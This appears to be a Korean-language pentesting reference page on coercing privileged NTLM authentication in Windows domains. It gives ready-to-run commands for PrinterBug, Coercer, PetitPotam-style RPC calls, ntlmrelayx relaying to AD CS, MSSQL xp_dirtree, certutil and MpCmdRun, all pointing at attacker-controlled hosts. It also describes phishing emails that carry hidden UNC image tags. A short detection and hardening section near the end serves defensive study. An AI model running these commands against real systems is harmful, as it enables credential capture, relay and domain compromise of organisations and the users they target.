# <span class="translation-source-anchor" id="force-ntlm-privileged-authentication"></span>NTLM 권한 인증 강제

{{#include ../../banners/hacktricks-training.md}}

## SharpSystemTriggers

[**SharpSystemTriggers**](https://github.com/cube0x0/SharpSystemTriggers)는 타사 종속성을 피하기 위해 MIDL 컴파일러를 사용해 C#으로 작성한 **원격 인증 트리거** **모음**입니다.

## <span class="translation-source-anchor" id="spooler-service-abuse"></span>스풀러 서비스 악용

_**인쇄 스풀러**_ 서비스가 **활성화되어** 있으면, 이미 알고 있는 일부 AD 자격 증명을 사용해 도메인 컨트롤러의 인쇄 서버에 새 인쇄 작업이 있는지 **요청**하고 **업데이트**를 받은 다음 **알림을 특정 시스템으로 보내도록** 지시하면 됩니다.\
프린터가 임의의 시스템에 알림을 보낼 때는 해당 **시스템**에 **인증해야** 한다는 점에 유의하세요. 따라서 공격자는 _**인쇄 스풀러**_ 서비스가 임의의 시스템에 인증하도록 유도할 수 있으며, 서비스는 이 인증에 **컴퓨터 계정**을 사용합니다.

내부적으로, 고전적인 **PrinterBug** 프리미티브는 **`\\PIPE\\spoolss`** 를 통해 **`RpcRemoteFindFirstPrinterChangeNotificationEx`** 를 악용합니다. 공격자는 먼저 프린터/서버 핸들을 연 다음, `pszLocalMachine`에 가짜 클라이언트 이름을 지정합니다. 그러면 대상 스풀러가 **공격자가 제어하는 호스트로 돌아가는** 알림 채널을 생성합니다. 따라서 이 공격의 효과는 직접적인 코드 실행이 아니라 **아웃바운드 인증 유도**입니다.<sup>[[2]](#references)</sup>\
스풀러 자체의 **RCE/LPE**를 찾고 있다면 [PrintNightmare](printnightmare.md)를 확인하세요. 이 페이지는 **인증 유도 및 릴레이**에 초점을 둡니다.

### <span class="translation-source-anchor" id="finding-windows-servers-on-the-domain"></span>도메인에서 Windows 서버 찾기

PowerShell을 사용해 Windows 호스트 목록을 확인하세요. 서버는 대개 우선순위가 가장 높은 대상이므로 먼저 서버에 집중하세요:

```bash
Get-ADComputer -Filter {(OperatingSystem -like "*Windows Server*") -and (Enabled -eq $true)} -Properties DNSHostName |
  Select-Object -ExpandProperty DNSHostName > servers.txt
```

### <span class="translation-source-anchor" id="finding-spooler-services-listening"></span>수신 대기 중인 스풀러 서비스 찾기

@mysmartlogin(Vincent Le Toux)의 [SpoolerScanner](https://github.com/NotMedic/NetNTLMtoSilverTicket)를 약간 수정한 버전을 사용해 스풀러 서비스가 수신 대기 중인지 확인하세요:

```bash
. .\Get-SpoolStatus.ps1
ForEach ($server in Get-Content servers.txt) {Get-SpoolStatus $server}
```

Linux에서는 `rpcdump.py`를 사용해 **MS-RPRN** 프로토콜을 찾아볼 수도 있습니다:

```bash
rpcdump.py DOMAIN/USER:PASSWORD@SERVER.DOMAIN.COM | grep MS-RPRN
```

또는 Linux에서 **NetExec/CrackMapExec**으로 호스트를 빠르게 테스트하세요:

```bash
nxc smb targets.txt -u user -p password -M spooler
```

스풀러 엔드포인트의 존재 여부만 확인하는 대신 **인증 유도 공격 표면을 열거**하려면 **Coercer 검사 모드**를 사용하세요:<sup>[[5]](#references)</sup>

```bash
coercer scan -u user -p password -d domain -t TARGET --filter-protocol-name MS-RPRN
coercer scan -u user -p password -d domain -t TARGET --filter-pipe-name spoolss
```

이는 EPM에서 엔드포인트를 확인해도 인쇄 RPC 인터페이스가 등록되어 있다는 사실만 알 수 있기 때문에 유용합니다. 그렇다고 현재 권한으로 모든 인증 유도 방식에 접근할 수 있거나 호스트가 사용 가능한 인증 흐름을 발생시킨다는 **보장**은 없습니다.

### <span class="translation-source-anchor" id="ask-the-service-to-authenticate-against-an-arbitrary-host"></span>서비스에 임의의 호스트에 인증하도록 요청하기

[원본 저장소에서 SpoolSample을](https://github.com/leechristensen/SpoolSample) 컴파일할 수 있습니다.

```bash
SpoolSample.exe <TARGET> <RESPONDERIP>
```

또는 Linux를 사용한다면 [**3xocyte의 dementor.py**](https://github.com/NotMedic/NetNTLMtoSilverTicket)나 [**printerbug.py**](https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py)를 사용하세요.

```bash
python dementor.py -d domain -u username -p password <RESPONDERIP> <TARGET>
printerbug.py 'domain/username:password'@<Printer IP> <RESPONDERIP>
```

**Coercer**를 사용하면 스풀러 인터페이스를 직접 대상으로 삼아 어떤 RPC 메서드가 노출되어 있는지 추측하지 않아도 됩니다:<sup>[[5]](#references)</sup>

```bash
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-protocol-name MS-RPRN
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-method-name RpcRemoteFindFirstPrinterChangeNotificationEx
```

### <span class="translation-source-anchor" id="modern-rpc-over-tcp-callbacks"></span>최신 RPC-over-TCP 콜백

성공적인 `RpcRemoteFindFirstPrinterChangeNotificationEx` 호출이 반드시 TCP/445 트래픽을 발생시킨다고 가정하지 마세요. **Windows 11 22H2 이상에서는 기본적으로 인쇄 통신에 RPC over TCP를 사용합니다**; 정책을 적용하거나 `RpcUseNamedPipeProtocol=1`을 설정해 복원하지 않는 한, 명명된 파이프를 통한 RPC는 비활성화됩니다. 따라서 SMB만 수신하는 레거시 리스너는 트리거가 전송되었다고 보고하면서도 콜백은 전혀 받지 못할 수 있습니다. Microsoft는 일반적인 인쇄 RPC에 TCP/135(Endpoint Mapper)와 동적 RPC 포트를 사용한다고 설명하며, 조직은 이 포트 범위를 제한하거나 고정 인쇄 RPC 포트를 선택할 수 있습니다.<sup>[[10]](#references)</sup>

최신 **Impacket `ntlmrelayx.py`** 에는 RPC 릴레이 서버와 작은 Endpoint Mapper가 포함되어 있으며, 기본적으로 TCP/135에서 활성화됩니다. 이 지원은 PrinterBug에서 AD CS로 이어지는 체인이 시연된 사례를 바탕으로 2025년 6월에 병합되었습니다. 이를 통해 피해자가 SMB/WebDAV로 폴백하지 않더라도 인증된 RPC 콜백을 릴레이할 수 있습니다.<sup>[[11]](#references)</sup>

RPC 릴레이/EPM 지원은 **Impacket 0.13.0 이상**에 포함되어 있습니다. TCP/135 리스너가 실행되지 않는 문제를 디버깅하기 전에, 구버전 패키지의 `ntlmrelayx.py`가 실행되고 있지 않은지 확인하세요. 도움말 출력에 RPC 서버 옵션 두 가지가 모두 표시되어야 합니다.<sup>[[12]](#references)</sup>

```bash
python3 -m pip show impacket | grep '^Version:'
ntlmrelayx.py -h | grep -E -- '--rpc-port|--no-rpc-server'
```

```bash
# Recent Impacket: the RPC/EPM listener starts automatically on TCP/135
# Use --template DomainController instead when coercing a DC
sudo ntlmrelayx.py -t 'http://ca.corp.local/certsrv/certfnsh.asp' \
  --adcs --template Machine -smb2support

# Trigger after the listener is ready; use a name/address reachable by the victim
printerbug.py 'corp.local/user:password'@TARGET ATTACKER_FQDN
```

릴레이 출력에서 `Setting up RPC Server on port 135`와 `RPCD: Received connection`을 찾으세요. RPC 호출이 예상된 오류를 반환하지만 리스너에 아무것도 도달하지 않는다면, 피해자 시스템의 인쇄 RPC 전송 정책, 아웃바운드 필터링, DNS 확인 여부, 그리고 다른 프로세스가 이미 TCP/135를 사용 중인지 확인하세요. 또한 `ntlmrelayx`를 `--no-rpc-server` 옵션과 함께 실행하지 않았는지 확인하세요.

### <span class="translation-source-anchor" id="forcing-http-instead-of-smb-with-webclient"></span>WebClient를 사용해 SMB 대신 HTTP 강제하기

여전히 **명명된 파이프를 통한 RPC**를 사용하는 시스템(레거시 빌드 또는 정책으로 복원된 동작)에서는 일반적으로 기존 PrinterBug가 `\\attacker\share`에 대한 **SMB** 인증을 유발합니다. 이는 여전히 **캡처**, **HTTP 대상에 대한 릴레이** 또는 **SMB 서명이 없는 환경에서의 릴레이**에 유용합니다.\
하지만 **SMB에서 SMB로** 릴레이하는 것은 **SMB 서명** 때문에 차단되는 경우가 많으므로, 운영자는 대신 **HTTP/WebDAV** 인증을 강제하는 방식을 선호할 수 있습니다. 이는 위에서 설명한 RPC-over-TCP 동작에 대한 폴백이 아닙니다.

대상에서 **WebClient** 서비스가 실행 중이라면, Windows가 **HTTP를 통한 WebDAV**를 사용하도록 리스너를 지정할 수 있습니다:

```bash
printerbug.py 'domain/username:password'@TARGET 'ATTACKER@80/share'
coercer coerce -u user -p password -d domain -t TARGET -l ATTACKER --http-port 80 --filter-protocol-name MS-RPRN
```

이는 **`ntlmrelayx --adcs`** 또는 다른 HTTP 릴레이 대상을 연결할 때 특히 유용합니다. 강제된 연결에서 SMB 릴레이가 가능한지에 의존하지 않아도 되기 때문입니다. 중요한 주의 사항은 HTTP/WebDAV 방식을 사용하려면 피해자 시스템에서 **WebClient가 실행 중이어야 한다**는 점입니다.

### <span class="translation-source-anchor" id="combining-with-unconstrained-delegation"></span>무제한 위임과 결합하기

공격자가 [무제한 위임](unconstrained-delegation.md)으로 구성된 컴퓨터를 장악한 경우, **프린터가 해당 컴퓨터에 인증하도록 강제할** 수 있습니다. 그러면 프린터 컴퓨터 계정의 **TGT**가 무제한 위임 호스트의 메모리에 캐시되며, 공격자는 이를 가져와 [티켓 전달(Pass the Ticket)](pass-the-ticket.md)에 재사용할 수 있습니다.

### <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>탐지 및 보안 강화 참고 사항

인쇄 작업이 필요하지 않은 DC, PAW 또는 서버에서 PrinterBug를 제거하는 가장 확실한 방법은 Spooler를 중지하고 사용하지 않도록 설정하는 것입니다. 인쇄가 필요한 경우, 콜백 경로에서 TCP/445를 차단하는 것만으로 충분하다고 가정하지 말고, 가능한 모든 릴레이 대상(SMB 서버 서명, LDAP 서명/채널 바인딩, AD CS 같은 HTTP 서비스의 EPA)을 보안 강화하세요.<sup>[[1]](#references)</sup>

```powershell
Stop-Service Spooler -Force
Set-Service Spooler -StartupType Disabled
```

호스트에서 여전히 **로컬 인쇄**가 필요하다면, 더 제한적인 제어 방법인 GPO `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`를 사용할 수 있습니다. 이 설정은 스풀러가 원격 클라이언트 연결(및 프린터 공유)을 수락하지 못하게 하면서 서비스는 로컬에서 계속 사용할 수 있도록 합니다. 설정을 적용한 후 스풀러를 다시 시작하고 위의 MS-RPRN 연결 가능성 검사를 반복하세요.<sup>[[13]](#references)</sup>

인증된 MS-RPRN UUID `12345678-1234-abcd-ef00-0123456789ab` 호출(특히 비로컬 콜백 값이 포함된 opnum 62/65)과 스풀러 호스트에서 즉시 발생하는 아웃바운드 SMB, HTTP 또는 RPC 연결을 연관 지어 탐지해야 합니다. **인터페이스 UUID/opnum 및 출발지/목적지 쌍**을 기준선으로 삼으세요. `\PIPE\spoolss`에 대한 접근만 확인해서는 안 됩니다. 현재 인쇄 스택에서는 콜백이 RPC-over-TCP를 통해 이루어질 수 있기 때문입니다.<sup>[[1]](#references)[[10]](#references)[[11]](#references)</sup>

## <span class="translation-source-anchor" id="rpc-force-authentication"></span>RPC 강제 인증

[강제 실행기](https://github.com/p0dalirius/Coercer)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="rpc-unc-path-coercion-matrix-interfacesopnums-that-trigger-outbound-auth"></span>RPC UNC 경로 강제 인증 매트릭스(아웃바운드 인증을 유발하는 인터페이스/opnum)
- MS-RPRN(인쇄 시스템 원격 프로토콜)
  - 파이프: \\PIPE\\spoolss
  - UUID인 경우: 12345678-1234-abcd-ef00-0123456789ab
  - Opnum: 62 RpcRemoteFindFirstPrinterChangeNotification; 65 RpcRemoteFindFirstPrinterChangeNotificationEx
  - 도구: PrinterBug / SpoolSample / Coercer<sup>[[1]](#references)[[6]](#references)</sup>
- MS-PAR(인쇄 시스템 비동기 원격)
  - 파이프: \\PIPE\\spoolss
  - UUID가 다음과 같으면: 76f03f96-cdfd-44fc-a22c-64950a001209
  - 참고: 동일한 스풀러 파이프의 비동기 인쇄 인터페이스입니다. Coercer를 사용해 지정된 호스트에서 연결 가능한 메서드를 열거하세요.<sup>[[1]](#references)[[6]](#references)</sup>
- MS-EFSR(암호화 파일 시스템 원격 프로토콜)
  - 파이프: \\PIPE\\efsrpc(또한 \\PIPE\\lsarpc, \\PIPE\\samr, \\PIPE\\lsass, \\PIPE\\netlogon을 통해서도 사용 가능)
  - IF UUID: c681d488-d850-11d0-8c52-00c04fd90f7e ; df1941c5-fe89-4e79-bf10-463657acf44d
  - 흔히 악용되는 Opnum: 0, 4, 5, 6, 7, 12, 13, 15, 16
  - 도구: PetitPotam<sup>[[1]](#references)[[6]](#references)[[7]](#references)</sup>
- MS-DFSNM(DFS 네임스페이스 관리)
  - 파이프: \\PIPE\\netdfs
  - UUID인 경우: 4fc742e0-4a10-11cf-8273-00aa004ae673
  - Opnum: 12 NetrDfsAddStdRoot; 13 NetrDfsRemoveStdRoot
  - 도구: DFSCoerce<sup>[[1]](#references)[[6]](#references)[[8]](#references)</sup>
- MS-FSRVP (파일 서버 원격 VSS)
  - 파이프: \\PIPE\\FssagentRpc
  - 인터페이스 UUID: a8e0653c-2744-4389-a61d-7373df8b2292
  - Opnum: 8 IsPathSupported; 9 IsPathShadowCopied
  - 도구: ShadowCoerce<sup>[[1]](#references)[[6]](#references)[[9]](#references)</sup>
- MS-EVEN (이벤트 로그 원격 관리)
  - 파이프: \\PIPE\\even
  - 인터페이스 UUID: 82273fdc-e32a-18c3-3f78-827929dc23ea
  - Opnum: 9 ElfrOpenBELW
  - 도구: CheeseOunce<sup>[[1]](#references)</sup>

참고: 이러한 메서드는 UNC 경로(예: `\\attacker\share`)를 전달할 수 있는 매개변수를 받습니다. 처리될 때 Windows는 해당 UNC에 인증(컴퓨터/사용자 컨텍스트)하므로 NetNTLM 캡처 또는 릴레이가 가능합니다.\
스풀러 악용의 경우 **MS-RPRN opnum 65**가 가장 흔히 사용되고 문서화도 가장 잘된 기본 수단입니다. 프로토콜 사양에서 서버가 `pszLocalMachine`으로 지정된 클라이언트에 알림 채널을 생성한다고 명시적으로 설명하기 때문입니다.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="ms-even-elfropenbelw-opnum-9-coercion"></span>MS-EVEN: ElfrOpenBELW(opnum 9) 강제 인증
- 인터페이스: \\PIPE\\even을 통한 MS-EVEN(IF UUID 82273fdc-e32a-18c3-3f78-827929dc23ea)<sup>[[3]](#references)</sup>
- 호출 시그니처: ElfrOpenBELW(UNCServerName, BackupFileName="\\\\attacker\\share\\backup.evt", MajorVersion=1, MinorVersion=1, LogHandle)<sup>[[4]](#references)</sup>
- 영향: 대상은 제공된 백업 로그 경로를 열려고 시도하며 공격자가 제어하는 UNC에 인증합니다.<sup>[[1]](#references)</sup>
- 실제 활용: Tier 0 자산(DC/RODC/Citrix 등)이 NetNTLM을 내보내도록 강제한 다음, 이를 AD CS 엔드포인트(ESC8/ESC11 시나리오)나 기타 권한 있는 서비스로 릴레이합니다.<sup>[[1]](#references)</sup>

## PrivExchange

`PrivExchange` 공격은 **Exchange Server의 `PushSubscription` 기능**에서 발견된 결함으로 인해 발생합니다. 이 기능을 이용하면 사서함이 있는 모든 도메인 사용자가 Exchange 서버가 HTTP를 통해 클라이언트가 제공한 호스트에 인증하도록 강제할 수 있습니다.

기본적으로 **Exchange 서비스는 SYSTEM으로 실행**되며 과도한 권한이 부여됩니다(구체적으로 2019 누적 업데이트 이전에는 도메인에 대한 **WriteDacl 권한**을 보유합니다). 이 결함을 악용하면 **정보를 LDAP로 릴레이한 다음 도메인 NTDS 데이터베이스를 추출**할 수 있습니다. LDAP로 릴레이할 수 없는 경우에도 이 취약점을 이용해 도메인 내 다른 호스트로 릴레이하고 인증할 수 있습니다. 이 공격을 성공적으로 수행하면 인증된 도메인 사용자 계정만으로 도메인 관리자에게 즉시 접근할 수 있습니다.

## <span class="translation-source-anchor" id="inside-windows"></span>Windows 내부에서

이미 Windows 시스템 내부에 있다면 다음 명령을 사용해 권한이 있는 계정으로 Windows가 서버에 연결하도록 강제할 수 있습니다:

### Defender MpCmdRun

```bash
C:\ProgramData\Microsoft\Windows Defender\platform\4.18.2010.7-0\MpCmdRun.exe -Scan -ScanType 3 -File \\<YOUR IP>\file.txt
```

### MSSQL

```sql
EXEC xp_dirtree '\\10.10.17.231\pwn', 1, 1
```

[MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner)

```shell
# Issuing NTLM relay attack on the SRV01 server
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250
```

또는 다음 기법을 사용할 수 있습니다: [https://github.com/p0dalirius/MSSQL-Analysis-Coerce](https://github.com/p0dalirius/MSSQL-Analysis-Coerce)

### Certutil

certutil.exe LOLBin(Microsoft 서명 바이너리)을 사용해 NTLM 인증을 강제할 수도 있습니다:

```bash
certutil.exe -syncwithWU  \\127.0.0.1\share
```

## <span class="translation-source-anchor" id="html-injection"></span>HTML 인젝션

### <span class="translation-source-anchor" id="via-email"></span>이메일을 통한 방법

침해하려는 컴퓨터에 로그인하는 사용자의 **이메일 주소**를 알고 있다면, 다음과 같이 **1x1 이미지가 포함된 이메일**을 보내면 됩니다.

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

피해자가 이메일을 열면 Windows가 인증을 시도합니다.

### <span class="translation-source-anchor" id="mitm"></span>중간자 공격(MitM)

중간자 공격을 수행하고 피해자가 보는 페이지에 HTML을 삽입할 수 있다면, 다음과 같은 이미지를 삽입해 보세요:

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

## <span class="translation-source-anchor" id="other-ways-to-force-and-phish-ntlm-authentication"></span>NTLM 인증을 강제하고 피싱하는 다른 방법


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

## <span class="translation-source-anchor" id="cracking-ntlmv1"></span>NTLMv1 크래킹

[NTLMv1 챌린지를 캡처할 수 있다면 여기에서 크래킹 방법을 확인하세요](../ntlm/index.html#ntlmv1-attack).\
_NTLMv1을 크래킹하려면 Responder 챌린지를 "1122334455667788"로 설정해야 합니다._



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Unit 42 – 인증 강제 기법은 계속 진화한다](https://unit42.paloaltonetworks.com/authentication-coercion/)
- [2] [Microsoft – MS-RPRN: RpcRemoteFindFirstPrinterChangeNotificationEx (작업 번호 65)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/eb66b221-1c1f-4249-b8bc-c5befec2314d)
- [3] [Microsoft – MS-EVEN: 이벤트 로그 원격 프로토콜](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/55b13664-f739-4e4e-bd8d-04eeda59d09f)
- [4] [Microsoft – MS-EVEN: ElfrOpenBELW (작업 번호 9)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/4db1601c-7bc2-4d5c-8375-c58a6f8fc7e1)
- [5] [p0dalirius – Coercer](https://github.com/p0dalirius/Coercer)
- [6] [p0dalirius – Windows 강제 인증 방식](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [7] [PetitPotam (MS-EFSR)](https://github.com/topotam/PetitPotam)
- [8] [DFSCoerce (MS-DFSNM)](https://github.com/Wh04m1001/DFSCoerce)
- [9] [ShadowCoerce (MS-FSRVP)](https://github.com/ShutdownRepo/ShadowCoerce)
- [10] [Microsoft – Windows 11의 인쇄 RPC 연결 업데이트](https://learn.microsoft.com/en-us/troubleshoot/windows-client/printing/windows-11-rpc-connection-updates-for-print)
- [11] [Fortra Impacket – ntlmrelayx용 RPC 릴레이 서버 및 엔드포인트 매퍼](https://github.com/fortra/impacket/pull/1974)
- [12] [Fortra Impacket 0.13.0 릴리스](https://github.com/fortra/impacket/releases/tag/impacket_0_13_0)
- [13] [Microsoft – 정책 CSP: 인쇄 스풀러가 클라이언트 연결을 수락하도록 허용](https://learn.microsoft.com/en-us/windows/client-management/mdm/policy-csp-admx-printing2)
{{#include ../../banners/hacktricks-training.md}}
